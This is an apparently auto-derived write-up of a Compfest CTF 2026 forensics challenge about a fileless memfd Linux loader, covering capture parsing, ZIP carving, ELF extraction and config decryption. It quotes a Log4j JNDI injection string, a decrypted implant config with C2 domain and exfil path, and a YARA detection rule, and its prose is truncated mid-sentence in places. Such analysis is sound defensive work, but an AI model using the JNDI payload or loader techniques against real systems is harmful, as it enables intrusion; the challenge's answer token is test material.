# BurhanGuild Loader Incident

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C9189661C1E8256`
> Repository: hax1ng/compfest-ctf-2026
> Original path: forensics/burhanguild-loader-incident/README.md
> Source: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/forensics/burhanguild-loader-incident/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `malware_analysis`
**Platform:** Compfest CTF 2026
**Difficulty:** 

## Description

An internal Linux gateway was isolated after conflicting telemetry. The live-response package contains volatile captures and remnants recovered from deleted storage. Determine which evidence belongs to the same event and submit the final incident proof token. The attachment is a live-response bundle: five synthetic memory captures (in a custom BGMR format) and eight binary pages salvaged from deleted storage. The storyline is that telemetry conflicts — some of the evidence is bait from different machines. Our job is to correlate the real memory capture with the right deleted file, reverse the in-memory implant to decrypt its configuration, assemble a structured proof token, and submit it to a verification service that hands back the CTF flag.

## Concept

Reproduce the documented solution for BurhanGuild Loader Incident and recover the flag.

## Objective

Reproduce the documented solution for BurhanGuild Loader Incident and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 4/4 snippets parsed; none executed.

## Indicators

- Evidence inventory
- Parsing BGMR captures with `bgloader_hunt.py
- Key A812 metadata
- Suspicious process chain in A812

## Tools

netcat, python, strings, file

## Phases

### analysis: Evidence inventory

The large raw evidence files (memory captures, deleted pages, the carved .so) are not kept in this repo — only the analysis tooling is. First step: verify everything against the integrity manifest. Every file passes, so differences between captures are intentional puzzle design, not download corruption.

**Expected:** artifacts/captures/capture_*.raw    # five BGMR v3 memory snapshots
artifacts/deleted_pages/page_*.bin  # eight raw page dumps recovered from storage
artifacts/integrity_manifest.json   # SHA-256 reference for every supplied file

### analysis: Parsing BGMR captures with `bgloader_hunt.py`

bgloader_hunt.py is a custom parser for the BGMR v3 binary format. Each capture is a stream of tagged records (think TLVs with a 4-byte BGMR magic, a version byte, a type byte, and a 4-byte big-endian length). The tool exposes nine views: We ran all views against all five captures: Several captures contain plausible attack artifacts, but only capture_A812.raw produces an internally consistent story that also ties to a deleted-page archive — that is the intended correlation test.

```bash
for f in artifacts/captures/*.raw; do
    echo "=== $f ==="
    for view in metadata processes environment heap maps network files supply; do
        python3 bgloader_hunt.py -f "$f" "$view"
    done
done
```

**Expected:** carve-region  environment  files  heap  maps
metadata      network      processes  supply

### analysis: Key A812 metadata

Perform the documented Key A812 metadata step.

Documented artifact:
Capture ID:   A812
Host:         orion-lab
Capture time: 2026-05-05T11:09:18Z
Boot ID:      9b04d314505df0567af1800e09508fb37b15be4c

### analysis: Suspicious process chain in A812

PID 4787 appears in the memory scan but is absent from the normal process list — a classic rootkit evasion pattern. A legitimate kernel worker thread never has a network connection, a writable/executable deleted memfd, or an open staging ZIP. Everything about it is wrong. Other notable records from A812: The ${lower:x} obfuscation in the JNDI string is a Log4j evasion trick — lowercase character substitution to bypass naive string-match detectors. Expanded, it normalizes to: This normalized form

Documented artifact:
${jndi:ldap://{target_ip}:1389/BurhanGuild}

**Expected:** PID 4693  java           started 11:07:44Z
PID 4742  pkexec         started 11:08:17Z  (child of Java)
PID 4787  [kworker/u8:7] started 11:08:22Z  (child of pkexec)

### analysis: The Vulnerability / Core Concept

This challenge models a memory-only (fileless) loader: the malicious shared library (libpam_bg.so) exists only in an anonymous memfd mapping, never touches disk in a named path, and disguises its process as a kernel worker thread. The four pillars of that technique: 1. memfd_create() — creates an anonymous in-memory file descriptor with no path in /proc/pid/fd that links to the real filesystem. The name shown in /proc/self/maps is whatever string the attacker chose (memfd:libpam_bg.so), not a re

Documented artifact:
rule BurhanGuild_Memory_Loader {
    strings:
        $elf  = { 7f 45 4c 46 02 01 01 }
        $cfg  = "CFG3"
        $memfd = "memfd:libpam_bg.so"
    condition:
        2 of them
}

**Expected:** shown in /proc/self/maps is whatever string the attacker chose (memfd:libpam_bg.

### analysis: Step 1 — Find and correlate the deleted archive

The eight deleted pages are mostly noise. We scan each for a ZIP local-file header (PK\x03\x04) and end-of-central-directory record (PK\x05\x06) to carve embedded archives: Four pages yield ZIPs. The one from page_05.bin starts at offset 394146 and is exactly 473 bytes — matching the deleted-file size recorded in A812. Its SHA-256: Inside that archive, case_fragment.json confirms the match across five independent fields: The other carved archives identify themselves as staging-node / staging-cac

```python
from pathlib import Path
import struct

out = Path("work/carved")
out.mkdir(parents=True, exist_ok=True)

for page in Path("artifacts/deleted_pages").glob("page_*.bin"):
    data = page.read_bytes()
    start = data.find(b"PK\x03\x04")
    eocd  = data.find(b"PK\x05\x06")
    if start < 0 or eocd < 0:
        continue
    comment_length = struct.unpack_from("<H", data, eocd + 20)[0]
    archive = data[start : eocd + 22 + comment_length]
    (out / f"{page.stem}.zip").write_bytes(archive)
```

**Expected:** 4bd20e26a2e63e75af61b07af3cf5dc219ca11a018588a3ce0ee4564338cf64a

### analysis: Step 1 — Find and correlate the deleted archive (command 2)

The eight deleted pages are mostly noise. We scan each for a ZIP local-file header (PK\x03\x04) and end-of-central-directory record (PK\x05\x06) to carve embedded archives: Four pages yield ZIPs. The one from page_05.bin starts at offset 394146 and is exactly 473 bytes — matching the deleted-file size recorded in A812. Its SHA-256: Inside that archive, case_fragment.json confirms the match across five independent fields: The other carved archives identify themselves as staging-node / staging-cac

Documented artifact:
{
  "capture_id": "A812",
  "case_id":    "BG-IR-2026-0505",
  "collection": "gateway-transfer",
  "evidence_ref": "EV-B1DC93988DBC",
  "host":       "orion-lab",
  "sequence":   "ed75ca67fea0a59a"
}

**Expected:** 4bd20e26a2e63e75af61b07af3cf5dc219ca11a018588a3ce0ee4564338cf64a

### analysis: Step 2 — Carve the in-memory loader ELF

bgloader_hunt.py handles this directly. Record type 9 is the raw bytes of the mapped ELF region: The hash matches the maps record exactly — we have the right artifact.

```bash
python3 bgloader_hunt.py \
    -f artifacts/captures/capture_A812.raw \
    carve-region -o work/region_A812.so
```

**Expected:** ELF 64-bit LSB shared object, x86-64, dynamically linked, stripped
sha256: 1858064aa10396aafa565583707a0084c21370868e26d93b63309133687be223

### exploitation: Step 3 — Decrypt the implant configuration

Static analysis of the stripped .so reveals three routines: All inputs are already known from the A812 records. decrypt_ctypes.py calls the decoder function directly by computing the library's load base from /proc/self/maps and constructing a raw function pointer via ctypes — no reimplementation needed: The decoder returns 558 bytes of JSON. The key fields: Sanity check: stripping the crc32 field and computing CRC-32 over the remaining compact JSON reproduces b41d727b. The config is internally v

```python
import ctypes, os

sample = os.path.realpath("work/region_A812.so")
lib    = ctypes.CDLL(sample)

base = None
for line in open("/proc/self/maps"):
    if sample in line and line.split()[2] == "00000000":
        base = int(line.split("-")[0], 16)
        break

Decoder = ctypes.CFUNCTYPE(
    ctypes.c_int,
    ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p,
    ctypes.c_void_p, ctypes.c_size_t,
)
decode = Decoder(base + 0x1500)

mutex  = ctypes.create_string_buffer(b"bguild-ce104cb0")
seed   = ctypes.create_string_buffer(bytes.fromhex("a01fb1f61e9116a6"))
build  = ctypes.create_string_buffer(bytes.fromhex("542715c2e46252e4d790"))
output = ctypes.create_string_buffer(0x230)

length = decode(mutex, seed, build, output, len(output))
open("work/config.bin", "wb").write(output.raw[:length])
```

**Expected:** 360251a5def08d12cb71e72d5a1609b0d34c9dfc9520197ad8b0cc2cd7cfb76b

### exploitation: Step 3 — Decrypt the implant configuration (command 2)

Static analysis of the stripped .so reveals three routines: All inputs are already known from the A812 records. decrypt_ctypes.py calls the decoder function directly by computing the library's load base from /proc/self/maps and constructing a raw function pointer via ctypes — no reimplementation needed: The decoder returns 558 bytes of JSON. The key fields: Sanity check: stripping the crc32 field and computing CRC-32 over the remaining compact JSON reproduces b41d727b. The config is internally v

Documented artifact:
{
  "c2_domain":   "morrow-gate.wreckit.invalid",
  "c2_port":     8443,
  "campaign":    "side-door-crown",
  "crc32":       "b41d727b",
  "exfil_path":  "/api/v3/guild/sync",
  "implant_id":  "BG-94C2A04EC6",
  "magic":       "BGCF",
  "sleep_jitter": 37,
  "version":     3
}

**Expected:** 360251a5def08d12cb71e72d5a1609b0d34c9dfc9520197ad8b0cc2cd7cfb76b

### analysis: Step 4 — Assemble the proof token

The decrypted config includes a digest recipe. Concatenate these five fields with | as separator: SHA-256 of that string: Slot all values into the token schema:

Documented artifact:
${jndi:ldap://{target_ip}:1389/BurhanGuild}|542715c2e46252e4d790|BG-94C2A04EC6|morrow-gate.wreckit.invalid|4bd20e26a2e63e75af61b07af3cf5dc219ca11a018588a3ce0ee4564338cf64a

**Expected:** 836d4fce93ec7b3077ab7c97820d29515ea5609cf346e40b76973ca37e2418ed

### analysis: Step 4 — Assemble the proof token (command 2)

The decrypted config includes a digest recipe. Concatenate these five fields with | as separator: SHA-256 of that string: Slot all values into the token schema:

Documented artifact:
BGLPROOF{orion-lab__cap-A812__loader-4787__implant-BG-94C2A04EC6__build-542715c2e46252e4d790__config-360251a5def08d12cb71e72d5a1609b0d34c9dfc9520197ad8b0cc2cd7cfb76b__archive-4bd20e26a2e63e75af61b07af3cf5dc219ca11a018588a3ce0ee4564338cf64a__digest-836d4fce93ec7b3077ab7c97820d29515ea5609cf346e40b76973ca37e2418ed}

**Expected:** 836d4fce93ec7b3077ab7c97820d29515ea5609cf346e40b76973ca37e2418ed

## Lessons Learned

- memfd_create for fileless loaders.
- The whole point of memfd is that the payload never touches a named path on disk.
- Detection requires inspecting /proc/pid/maps (or equivalent memory capture) for regions marked rwxp whose name contains (deleted) or starts with memfd:.
- Disk-based antivirus and file integrity monitoring are blind to this.
- YARA rules applied to process memory are the right countermeasure — exactly what burhanguild_memory_rules.yar demonstrates.
- Process hiding via list unlinking.

## Source

- Repository: `hax1ng/compfest-ctf-2026`
- Path: `forensics/burhanguild-loader-incident/README.md`
- Commit: `aa0743c843bd72a77c79b2bfd77c1d32521d75bb`
- URL: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/forensics/burhanguild-loader-incident/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
